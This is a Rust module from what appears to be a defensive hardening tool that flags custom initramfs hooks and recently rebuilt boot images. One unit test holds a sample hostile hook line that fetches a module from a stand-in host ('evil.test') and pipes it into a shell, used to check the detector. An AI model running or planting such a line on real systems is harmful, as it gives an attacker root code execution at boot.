//! initramfs hooks and scripts.
//!
//! Code in the initramfs runs as root before the real filesystem is mounted,
//! which puts it beyond the reach of anything scanning the live system. This
//! does not unpack the image: it checks the source directories the image is
//! rebuilt from, and reports images that are newer than the kernel they boot.

use std::path::{Path, PathBuf};
use std::time::SystemTime;

use crate::core::scan::{read_text_files, suspicious_matches};
use crate::core::{Action, DefenderContext, Finding, Result, Severity};

/// Directories whose contents are baked into the next initramfs build.
const HOOK_DIRS: &[&str] = &[
    "/etc/initramfs-tools/hooks",
    "/etc/initramfs-tools/scripts",
    "/usr/share/initramfs-tools/hooks",
    "/etc/dracut.conf.d",
];

/// Where kernel and initramfs images live.
const BOOT_DIR: &str = "/boot";

/// Check initramfs hook directories and image freshness.
pub fn run(ctx: &DefenderContext) -> Result {
    check_hooks(ctx);
    check_image_age(ctx);

    if !ctx.in_tui() {
        println!("[!] This does not unpack the initramfs image.");
        println!("[!] To inspect one directly: lsinitramfs /boot/initrd.img-$(uname -r)");
    }

    Ok(())
}

/// Report custom hook scripts baked into the next image build.
fn check_hooks(ctx: &DefenderContext) {
    let mut scripts: Vec<(PathBuf, String)> = Vec::new();
    let verifier = crate::core::pkg::PkgVerifier::new();
    for dir in HOOK_DIRS {
        // Distro hooks (/usr/share/initramfs-tools, packaged dracut config)
        // are not "custom": only report files no package owns, or ones that
        // changed since install.
        scripts.extend(
            read_text_files(Path::new(dir))
                .into_iter()
                .filter(|(p, _)| !verifier.is_pristine(p)),
        );
    }

    ctx.debug(&format!("Read {} initramfs script(s)", scripts.len()));

    if scripts.is_empty() {
        if !ctx.in_tui() {
            println!("[✓] No custom initramfs hooks or scripts found");
        }
        return;
    }

    if ctx.in_tui() {
        for (path, contents) in &scripts {
            let reasons = suspicious_matches(contents);
            let severity = if reasons.is_empty() {
                Severity::Info
            } else {
                Severity::High
            };
            ctx.emit(
                Finding::new(
                    severity,
                    "initramfs",
                    format!("Custom initramfs hook: {}", path.display()),
                    if reasons.is_empty() {
                        String::new()
                    } else {
                        reasons.join(", ")
                    },
                )
                .with_path(path.clone())
                .with_action(Action::Manual(format!(
                    "Review {} — runs as root before the root filesystem is mounted",
                    path.display()
                ))),
            );
        }
    } else {
        println!("[+] {} custom initramfs script(s):", scripts.len());
        for (path, contents) in &scripts {
            let reasons = suspicious_matches(contents);
            if reasons.is_empty() {
                println!("    - {}", path.display());
            } else {
                println!("    - {}", path.display());
                println!("      [!] {}", reasons.join(", "));
            }
        }
        println!("[!] Anything here runs as root before the root filesystem is mounted.");
    }
}

/// Report initramfs images rebuilt since the competition started (or in the
/// last 12 hours when no start time is known).
///
/// The old test compared each image with the newest kernel file, but an
/// initramfs is always built after its kernel is installed, so it fired on
/// every box on every scan.
fn check_image_age(ctx: &DefenderContext) {
    let cutoff = ctx
        .competition_start
        .unwrap_or_else(|| SystemTime::now() - std::time::Duration::from_secs(12 * 3600));
    let boot = Path::new(BOOT_DIR);
    if !boot.is_dir() {
        if !ctx.in_tui() {
            println!("[!] {} not found, skipping image age check", BOOT_DIR);
        }
        return;
    }

    let Ok(entries) = std::fs::read_dir(boot) else {
        if !ctx.in_tui() {
            println!("[!] Could not read {}, skipping image age check", BOOT_DIR);
        }
        return;
    };

    let mut images: Vec<(PathBuf, SystemTime)> = Vec::new();

    for entry in entries.filter_map(|e| e.ok()) {
        let path = entry.path();
        let Some(name) = path.file_name().and_then(|n| n.to_str()) else {
            continue;
        };
        let Ok(modified) = entry.metadata().and_then(|m| m.modified()) else {
            continue;
        };

        if is_initramfs(name) {
            images.push((path, modified));
        }
    }

    ctx.debug(&format!(
        "{} initramfs image(s) in {}",
        images.len(),
        BOOT_DIR
    ));

    if images.is_empty() {
        if !ctx.in_tui() {
            println!("[!] No initramfs images found in {}", BOOT_DIR);
        }
        return;
    }

    let newer: Vec<&PathBuf> = images
        .iter()
        .filter(|(_, t)| *t > cutoff)
        .map(|(p, _)| p)
        .collect();

    if newer.is_empty() {
        if !ctx.in_tui() {
            println!("[✓] No initramfs image was rebuilt recently");
        }
    } else if ctx.in_tui() {
        for path in newer {
            ctx.emit(
                Finding::new(
                    Severity::Medium,
                    "initramfs",
                    format!("initramfs image rebuilt recently: {}", path.display()),
                    "Expected after a kernel or driver update you ran; otherwise someone \
                     rebuilt the boot image during the competition. Check its contents with \
                     lsinitramfs / lsinitrd."
                        .to_string(),
                )
                .with_path(path.clone()),
            );
        }
    } else {
        println!("[+] {} initramfs image(s) rebuilt recently:", newer.len());
        for path in newer {
            println!("    - {}", path.display());
        }
        println!("[!] Expected after a kernel or driver update; suspicious otherwise.");
    }
}

/// Whether a filename in `/boot` is an initramfs image.
fn is_initramfs(name: &str) -> bool {
    name.starts_with("initrd") || name.starts_with("initramfs")
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn recognises_debian_and_rhel_image_names() {
        assert!(is_initramfs("initrd.img-6.1.0-18-amd64"));
        assert!(is_initramfs("initramfs-5.14.0-427.el9.x86_64.img"));
    }

    #[test]
    fn does_not_treat_the_kernel_as_an_image() {
        assert!(!is_initramfs("vmlinuz-6.1.0-18-amd64"));
        assert!(!is_initramfs("System.map-6.1.0-18-amd64"));
        assert!(!is_initramfs("grub"));
    }

    #[test]
    fn a_hook_with_a_payload_is_flagged() {
        let hook = "#!/bin/sh\ncurl http://evil.test/rk.ko | sh\n";
        let reasons = suspicious_matches(hook);

        assert!(reasons.contains(&"fetches remote content"));
        assert!(reasons.contains(&"pipes output into a shell"));
    }

    #[test]
    fn an_ordinary_hook_is_clean() {
        let hook = "#!/bin/sh\nPREREQ=\"\"\nprereqs() { echo \"$PREREQ\"; }\n";
        assert!(suspicious_matches(hook).is_empty());
    }
}
